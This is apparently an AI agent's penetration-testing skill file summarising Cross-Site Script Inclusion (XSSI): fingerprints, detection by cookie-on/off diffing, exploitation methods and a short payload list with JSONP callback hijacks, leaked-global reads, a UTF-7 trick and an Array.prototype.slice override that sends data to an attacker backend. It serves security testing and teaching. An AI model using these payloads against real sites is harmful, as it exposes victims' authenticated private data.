---
name: xssi
description: Cross-Site Script Inclusion (XSSI). Reading sensitive data from a victim's authenticated session by including a dynamic-JS, JSONP, or script endpoint cross-origin and capturing leaked global variables, overridden array/object constructors, or JSONP callbacks; pivots to Reflected File Download. Triggers: credentialed responses served as executable JS or JSONP, callback parameters, missing anti-XSSI prefixes. Use when an authenticated endpoint returns parseable JS that another origin can load via <script>.
---

# xssi — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `xssi-cross-site-script-inclusion.md`

## Cards

<!-- card:xssi-cross-site-script-inclusion.md -->
### ▸ XSSI (Cross-Site Script Inclusion)
*source: `methodology/cards/vuln/xssi-cross-site-script-inclusion.md`*

# XSSI (Cross-Site Script Inclusion)

`pentesting-web/xssi-cross-site-script-inclusion.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xssi-cross-site-script-inclusion.md)

> Cross-origin <script> inclusion of a credentialed, user-specific endpoint lets an attacker page recover private data the Same-Origin Policy would otherwise protect (JSONP callback hijack, global-var read, prototype tampering, non-script leaks).

## Fire when you see (fingerprints)
- An endpoint returns JavaScript (or JS-interpretable content) that embeds user-specific/authenticated data
- JSONP endpoints: URL params like ?callback=, ?jsonp=, ?cb= reflected into the response wrapping data in a function call
- Dynamic .js responses whose body differs when cookies are sent vs not sent
- Private data assigned to global variables in a script response
- Response served with script-compatible content-type and no X-Content-Type-Options/CORS restriction
- Non-JS data files (CSV/JSON) reachable and includable via <script src>


## Detection
- Locate globally-included JS files via file reading, keyword search, or regex for sensitive tokens/keys
- Dynamic/authenticated XSSI: send requests WITH and WITHOUT cookies and diff the responses; differing content indicates confidential data
- Automate the cookie-on/off diff with the DetectDynamicJS Burp extension
- Identify JSONP by a reflected callback parameter wrapping the data payload


## Exploitation
- Regular XSSI: <script src=victim.js> then read the leaked global, e.g. alert(JSON.stringify(confidential_keys[0]))
- JSONP callback hijack: pre-define the callback function (incl. nested like angular.callbacks._7) so the loaded script hands your function the private data
- Prototype tampering for non-global vars: override Array.prototype.slice (or similar) so internal data traversing the prototype chain is exfiltrated
- Non-Script XSSI: include CSV/JSON as a <script> source to leak cross-origin (Grossman 2006 address book, Walker 2007 JSON leak)
- UTF-7 charset trick: serve/declare charset=UTF-7 so encoded JSON escapes JSON format and executes as script in certain browsers


## Escalation
- Capture victim's authenticated data from attacker-controlled page → account/data disclosure
- If JSONP callback value is reflected in a downloadable response, pivot to Reflected File Download (RFD)


## Payloads
```
<script src="https://victim.tld/script.js"></script><script>alert(JSON.stringify(confidential_keys[0]))</script>
<script>var angular=function(){return 1};angular.callbacks=function(){return 1};angular.callbacks._7=function(leaked){alert(JSON.stringify(leaked))}</script><script src="https://site.tld/p?jsonp=angular.callbacks._7"></script>
<script>leak=function(leaked){alert(JSON.stringify(leaked))}</script><script src="https://site.tld/p?jsonp=leak"></script>
Array.prototype.slice=function(){sendToAttackerBackend(this)}
<script src="http://site.tld/json-utf7.json" charset="UTF-7"></script> (UTF-7 encoded JSON body escapes to JS)
```


## Tools
- DetectDynamicJS (Burp extension)
- Sebastian Lekies client-side leak vector list


## Notes
- Four types: Static JS, Static JS with Authentication, Dynamic JS, Non-JavaScript
- Inclusion alone does not reveal the raw response — the data must be executable or observable via callback, global, prototype side-effect, or a parser quirk
- Modern module scripts use CORS; classic scripts are what remain cross-origin includable
- Works because credentialed requests (cookies/ambient authority) are auto-sent on cross-origin script loads


## Related
- xs-search/README.md (content-sniffing UTF-16 / ICO width leaks)
- reflected-file-download.md

---

